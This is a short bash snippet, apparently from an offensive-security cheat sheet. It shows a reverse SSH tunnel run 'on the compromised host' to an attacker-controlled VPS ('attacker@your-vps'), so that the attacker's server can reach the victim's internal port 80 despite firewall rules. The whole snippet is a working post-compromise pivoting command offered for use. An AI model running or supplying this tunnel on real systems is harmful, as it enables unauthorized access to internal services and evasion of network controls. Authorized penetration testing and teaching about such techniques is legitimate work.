#!/usr/bin/env bash
# On the compromised host (outbound SSH is allowed):
ssh -R 9090:localhost:80 attacker@your-vps
# Now your-vps:9090 connects to the compromised host's port 80
